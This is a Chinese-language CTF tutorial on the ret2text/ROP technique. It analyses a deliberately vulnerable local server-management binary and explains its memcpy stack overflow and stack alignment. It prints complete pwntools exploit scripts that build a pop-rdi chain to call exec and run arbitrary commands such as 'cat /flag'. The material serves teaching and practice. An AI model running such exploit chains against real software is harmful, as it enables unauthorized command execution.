ctf.pwn/二进制安全教程—ret2text
===
# 正文
## 情景演绎
我们假设下面这个情况（~~至于假设合不合理你别管，我也不知道~~\
有一个服务器管理程序有一个功能是查看文件系统\
并提供web管理页面\
web服务将用户输入转发给一个`专门函数A`\
`专门函数A`功能为接收一个路径并返回其信息（封装`ls`）

而你通过各种手段拿到了这个管理程序（的部分）

## 程序说明
本篇默认使用`amd64 c abi` (以后也是\
我们这里使用标准输入代替web管理程序输入`ls`参数并拼接命令执行并返回\
呃啊，下面这个信息感兴趣的自己查一下先，本篇不讲，有机会再说(欸嘿~
```shell
$ checksec ./pwn
[*] '/home/aza/ctf/pwn/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

## 程序分析
我们先使用ida（或者你喜欢的静态分析工具反编译其）
![func list](img/func_list.png)

我们先从main函数开始看
![func main](img/func_main.png)

首先函数申明了2个局部变量（局部变量存储在栈帧中）\
使用`read`从标准输入读取数据并存储在局部变量buf上
> `read`函数接受3个参数\
> 其中参数1接受一个文件描述符\
> 参数2接受内存地址\
> 参数3接受一个整数作为最大读入长度
> 文件描述符`0`默认为标准输入\
> 也就是说，其会将你给程序的输入保存在当前栈帧上的buf局部变量中\
> 另外，如果读入长度大于`0x100`（参数3）字节就只读取前`0x100`（防止缓冲区溢出）

注意到，我们的输入会被写到`buf`中，而`buf`本身有被分配`268`个字节，从buf开始到栈帧底部总共有`0x110`（272）字节，而我们最多输入`256`个字节，无法造成栈溢出

> 为什么需要栈溢出呢，`ret2text`顾名思义就是要通过控制一个函数（这里方便理解写函数）返回地址到`.text`段的攻击方法\
> 那么，怎么控制返回地址呢?\
> 上篇说到，函数被调用后返回需要知道返回到哪个地址（正常情况是调用语句的下一句）\
> 而这个地址会被保存在当前栈(帧)底的(内存地址)上方\
> 程序写内存时，会从内存低地址向高地址写入（包括栈上）\
> 因此通常栈溢出会破坏栈帧底部（内存较高地址）\
> 如果精心构造数据，可以精确将保存的用于恢复上一个栈帧的`rbp`和旧`rip`覆盖为我们想要的值\
> 前者可以实现栈迁移\
> 后者可以实现我们这篇要讲的(`ret2text`和`rop`)
>> 栈帧在内存中是连续的（除了两个栈帧中间可能会保存用于恢复上一个栈帧的数据和旧`rip`）\
>> 因此，栈溢出极有可能破坏上一个栈帧数据\
>> 不过考虑到栈溢出后通常不需要使用到以前的栈帧了...

但是这个程序能由我们控制的数据只有这一个
> 别问我怎么知道的，开上帝视角了（bushi

因此，我们继续跟踪这个数据

ta被作为参数传给`fstr`函数了（实际上传过去的是指向其在(栈上)内存的指针）\
我们看看`fstr`函数
![func fstr](img/func_fstr.jpg)
> 歌曲是 白鸟过河滩

这是一个过滤函数，防止命令注入用的（因为在exec函数中会将输入拼接在`ls `后面执行）\
会将输入数据中使用`\n`替换成`\0`并将（`\n` 换行符，关于转义字符如不清楚请自行查询，检索技能很重要哦~对于计算机来说，互联网上(几乎)什么都有）\
然后将第一个丰白名单字符替换为` `（空格）其后面一个替换为`#`\
这样下来，所以拼接命令都会变成注释了，也就防止了命令注入

好的，栈溢出没找到，还发现另一种办法被堵死了\
(另外，为了防止我们构造的数据被fstr修改，需要在开头加1个非白名单数据\
至于\n，只好希望payload中可以不需要吧

在`fstr`后会调用`set_ls_cmd`函数（两个参数，`fstr`修改后的用户输入和接收到用户输入的长度）
![func set_ls_cmd](img/func_set_ls_cmd.png)
> 歌曲是 积雪

欸~\
注意到，这里会把数据（用户输入）copy（`memcoy`）给一个距离rbp(指向的栈底)只有`0x40`（之后就不额外写10进制了）的栈上地址（局部变量）\
而这个被拷贝的源数据最大可以有`0x100`字节\
而`memcpy`的拷贝长度给的居然是在`main`被赋值的用户输入的原始数据长度（参数`a2`在`main`调用`set_ls_cmd`时传入`n`，即`read`函数返回值）
> 大概是这个部分是单独的人写的吧并且数据校验不严谨(?

那么，栈溢出点找到了，`ret2text`还需要什么呢?\
当然是`.text`段需要可以被利用的代码片段
我们接着看一看比如这个很可疑的exec函数\
![func exec](img/func_exec.jpg)
> 歌曲是 world.execute (me) ;

哦~\
这个函数作用是将参数1作为命令执行并将回显示保存在全局变量`files`上（内存`.bss`段）\
那么，我们所需要做的就是
调用`exec()`，并将参数设置成我们想要的指令\
怎么设置参数呢，最简单的办法就是按照调用约定将参数1放在`rdi`寄存器上\
但是，怎么放呢，别忘了`ret2text`从来没说自己只能调用函数啊\
`rdi`是寄存器，可以操作寄存器的指令有很多，而通过栈溢出，我们能在栈上写数据，此时`pop rdi`指令会很好用
> `pop rdi` 从`rsp`指向的地址(栈顶)弹出`64bit`(8Byte)数据到`rdi`\
> 可以理解为先将数据copy过去再增加`rsp`(缩小栈)

一般程序中`pop rdi`很多，但是不是所有`pop rdi`都可以用的\
如果`pop rdi`后面还跟着其它指令，那后面的指令是什么我们是不能控制的，所以需要`pop rdi`后面接`ret`（ret前可以有少量可控命令，~~大量也行，只是你会很头疼~~）
诶诶，那么，这个`ret`会将控制流返回到哪里呢，`ret`会`pop rip`(弹出栈顶`8Byte`到`rip`)\
可是，运行这个代码片段是其栈帧在哪？\
栈帧在`call`时(前后)建立，而我们没有`call`过程\
那`rsp`仍然在上一个栈帧，而上一个栈帧应该已经被销毁了\
但是`push`压栈和`pop`弹出可都不管栈帧，ta们只管操作`rsp`指向的地址和增加/减少`rsp`本身
![stack set_ls_cmd](img/stack_set_ls_cmd.png)
> 歌曲是 hello&bye，days

通过ida分析`set_ls_cmd`函数的栈布局\
（倒数第四行）`rbp`处的`s`是保存的上一个栈帧的栈底，正常在此栈帧销毁后被恢复到`rbp`寄存器\
`rbp+8`处的`r`是调用此函数时的`rip`即调用者的下一条语句的地址\
我们执行`pop rdi`代码片段后`rsp`应该在`rbp+16`(因为`ret`指令会增加`rsp`)\
因此我们需要在`rbp+16`处放置`pop rdi`的数据，也就是需要给`exec`的参数1（的指针，因为64位寄存器只能存64bit(位)数据）\
而`pop rdi`下一条`ret`会读取当前`rsp`也就是`rbp+16`处数据给`rip`那我们就可以控制其执行下一个命令片段\

这就是`ROP`/`Return Oriented Programming`面向返回编程/返回导向编程\
`ROP链`(被我们控制的执行链)就是程序

这里我们控制其执行`exec`函数，而此时`rdi`已经保存了我们给的命令(的指针)\
那么，我们给的命令就会被执行，结果保存在`.bss`中了\
我们只需要想办法打印出来就行\
不过，在此之前，我们似乎漏掉了什么\
`exec`的参数，如果我们想执行`pwd`命令（查看工作目录，由于子进程继承工作目录所以pwd能输出这个程序的工作目录），那么我们就需要`pop`一个`pwd`字符串的内存地址到`rdi`，可是，这个程序内存大概不会有所有想要指令的字符串，那怎么办呢\
我们手动输入?\
可是`read`将我们的输入保存在局部变量（栈上）\
即使没有开启PIE（自查）栈地址也不是固定的\
我们可以输入但是输入后其地址我们不知道

![rodata](img/rodata.jpg)
> 歌曲是 四风判词

注意到，在`fstr`函数的一个提示中出现了`cat /flag`\
好吧，这在`ctf`中大抵是够用了\
那倘若我把`flag`放在`/flag.txt`呢\
或者干脆去掉这个提示\
毕竟生产环境应该是没有人会专门写这种提示的吧...?

![func set_ls_cmd](img/func_set_ls_cmd.png)

注意到`set_ls_cmd`会把用户输入前加上`ls `给拷贝到`.bss`段，而这个地址是固定的
![bss](img/bss_ls_cmd.png)
> 歌曲是 Everything's Alright

那我们在输入中混入具体指令，我们不需要指定输入后第一次保存的栈地址，我们指向其在`.bss`的地址就行

至于打印/输出`files`中保存的命令执行结果
![text print](img/text_print.png)
我们使用`main`函数中已有的程序就行，将其加入`ROP链`\
后面就不用管，因为输出结果后就已经完成`任意代码执行`了
通常为了防止程序异常退出后标准输出缓冲区的内容不输出可以在`ROP链`最后手动调用`exit`或者其它可以强制输出的函数
这个程序print后已经有exit了，就不用管了 ~~:(，出题时候发现远程没法输出~~

## 编写exp
那么，我们已经梳理完了\
开始写exp攻击吧
首先我们还需要一些信息
```shell
$ ROPgadget --binary ./pwn --only 'pop|ret'
Gadgets information
============================================================
0x00000000004011ad : pop rbp ; ret
0x000000000040148a : pop rdi ; ret
0x000000000040101a : ret
0x0000000000401042 : ret 0x2f

Unique gadgets found: 4
```
通过`ROPgadget`获取Gadgets（代码片段）`pop rdi; ret`地址，使用方法自行查询
再加上通过`ida`已经获取到的信息
```python
pop_rdi_addr = 0x40148a # pop rdi; ret; 地址
print_out_addr = 0x40145E # 打印输出结果的代码片段
user_in_data_addr = 0x4044A0+3 # 用户输入被保存到.bss后的地址
# +3是因为前面有 b"ls "
```

我们使用`python`+`pwntool`编写exp（需要python基础）

```python
import pwn
from Tutorial.pwn_io import io, elf
# pwntool使用方法请自行查询，有空再补
# 好吧其实是懒得写啊哈哈哈...

pop_rdi_addr = 0x40148a
print_out_addr = 0x40145E
user_in_data_addr = 0x4044A0+3

io.send(b";;" + b"pwd\0" + b"a"*(0x40+8-3-6) + pwn.p64(pop_rdi_addr) + pwn.p64(user_in_data_addr+2) + pwn.p64(elf.symbols["exec"]) + pwn.p64(print_out_addr))

io.interactive()
```
运行
```shell
$ python ./ret2text.exp.py
[+] Starting local process './pwn': pid 51897
[*] '/home/aza/ctf/pwn/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Switching to interactive mode
这里不是web, 别想 &&cat /flag
[*] Got EOF while reading in interactive
$ 
[*] Process './pwn' stopped with exit code -11 (SIGSEGV) (pid 51897)
[*] Got EOF while sending in interactive
```
呃啊，退出代码`-11`段错误\
欸~\
那遇到这种情况怎么知道问题出在哪呢?

## pwndbg/gdb动态调试
请先自行安装pwndbg或者你喜欢的动态调试工具\
这里以pwndbg为例

我们在合适时机暂停与目标`elf`(程序)的交互（这里使用`input`）
> 虽然pwntool有自带相关方法和函数，但是我不喜欢用

然后使用`pwndbg --pid [目标pid]`命令对进程附加调试
![pid info](img/pid.png)
pid在这里

使用`b *[内存地址]`打断点，我们在`set_ls_cmd`函数返回前断点\
因为栈溢出点在这里
![b addr](img/b_addr.png)
使用c命令继续运行直到断点或者异常
![gdb c](img/gdb_c.png)

然后给脚本回车以结束input\
成功停在断点
然后我们输入`n`进行步过操作
> 步过（n）在`call`时会执行完`call`函数后再暂停程序\
> 步进（s）则是单步执行汇编

我们`rop`不会进行`call`（除非调用的代码片段内部有，但一般即使有也不需要关心）\
所以使用n即可\
输入一次n后直接回车就行，不输入指令默认执行上一条

直到遇到程序错误
![err info](img/err.png)
那么，看不懂怎么办\
请善用搜索引擎哦~\
ai也可以（甚至大部分情况下ai更方便了已经）

这里的崩溃是因为像`system`、`popen`等大量glibc库函数要求`RSP`（等，具体请自行查询）十六字节对齐（值/地址为16字节整数倍）（原因感兴趣的自行查询）

而`rsp`的加减是以8字节为单位的，极有可能无法对齐\
遇到这种情况可以在rop链中要求对齐的函数之前加入单条`ret`指令使`rsp`+8即可

我们修改代码
```python
import pwn
from Tutorial.pwn_io import io, elf

pop_rdi_addr = 0x40148a
print_out_addr = 0x40145E
user_in_data_addr = 0x4044A0+3

ret_addr = 0x40101a # 通过ROPgadget查找，或者ida也行，或者objdump也行

io.send(b";;" + b"pwd\0" + b"a"*(0x40+8-3-6) + pwn.p64(ret_addr) + pwn.p64(pop_rdi_addr) + pwn.p64(user_in_data_addr+2) + pwn.p64(elf.symbols["exec"]) + pwn.p64(print_out_addr))

io.interactive()
```
运行
```shell
$ python ./ret2text.exp.py
[+] Starting local process './pwn': pid 61087
[*] '/home/aza/ctf/pwn/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Switching to interactive mode
这里不是web, 别想 &&cat /flag
/home/aza/ctf/pwn
[*] Process './pwn' stopped with exit code 0 (pid 61087)
[*] Got EOF while reading in interactive
$ 
[*] Got EOF while sending in interactive
```
成功执行`pwd`了，稍微修改一下
```python
import pwn
from Tutorial.pwn_io import io, elf

pop_rdi_addr = 0x40148a
print_out_addr = 0x40145E
user_in_data_addr = 0x4044A0+3

ret_addr = 0x40101a

cmd = input("请输入命令: \n")
cmd = cmd.encode() + b"\0"
io.send(b";;" + cmd + b"a"*(0x40+8-3-len(cmd)-2) + pwn.p64(ret_addr) + pwn.p64(pop_rdi_addr) + pwn.p64(user_in_data_addr+2) + pwn.p64(elf.symbols["exec"]) + pwn.p64(print_out_addr))

io.interactive()
```

就可以执行任意命令了
```shell
$ python ./ret2text.exp.py
[+] Starting local process './pwn': pid 63904
[*] '/home/aza/ctf/pwn/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
请输入命令: 
cat /flag
[*] Switching to interactive mode
这里不是web, 别想 &&cat /flag
azaflag{local_root_flag}
[*] Process './pwn' stopped with exit code 0 (pid 63904)
[*] Got EOF while reading in interactive
$ 
[*] Interrupted
```

如果我们把程序中的`exit`删掉，那就可以通过`rop`到`main`不断重复实现`shell`的效果了

通常ctf中会给`system`函数调用`system("/bin/sh")`就会给你一个真的`shell`

另外，`io.interactive()`除了用于切换到交互模式，也用于接受程序输出\
你如果不写这行记得单独实现一下接收输出，不然python脚本会直接退出

# 相关资源
[示例程序源码](https://github.com/xzb23/ctf.Tutorial/blob/main/pwn/ret2text.c)

# 授权
[CC BY-NC-SA 3.0](https://creativecommons.org/licenses/by-nc-sa/3.0)

# ps
欢迎大佬指正